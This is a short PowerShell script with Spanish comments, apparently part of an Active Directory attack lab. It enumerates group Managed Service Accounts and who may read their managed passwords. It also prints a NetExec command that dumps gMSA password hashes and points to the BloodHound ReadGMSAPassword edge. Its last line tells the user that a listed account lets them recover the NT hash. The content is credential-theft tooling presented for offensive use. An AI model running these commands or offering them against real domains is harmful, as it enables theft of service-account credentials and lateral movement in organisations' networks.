# === EJECUTAR EN: un miembro del dominio (basta un usuario de dominio) ===
# Localiza las gMSA y QUIEN puede leer su contrasena gestionada (ReadGMSAPassword).
$ErrorActionPreference = 'SilentlyContinue'
Import-Module ActiveDirectory

Write-Host "[*] gMSA del dominio y principals autorizados a leer su contrasena:" -ForegroundColor Cyan
Get-ADServiceAccount -Filter * -Properties PrincipalsAllowedToRetrieveManagedPassword |
    Select-Object Name, @{n='PuedenLeer';e={ ($_.PrincipalsAllowedToRetrieveManagedPassword) -join ', ' }} |
    Format-Table -AutoSize

Write-Host "[i] Equivalentes:" -ForegroundColor Yellow
Write-Host "      NetExec:   nxc ldap DC -d lab.local -u user -p Pass --gmsa"
Write-Host "      BloodHound: arista ReadGMSAPassword (usuario -> gMSA)"
Write-Host "[i] Si TU cuenta (o un grupo tuyo) aparece en 'PuedenLeer', puedes recuperar el hash NT." -ForegroundColor Yellow
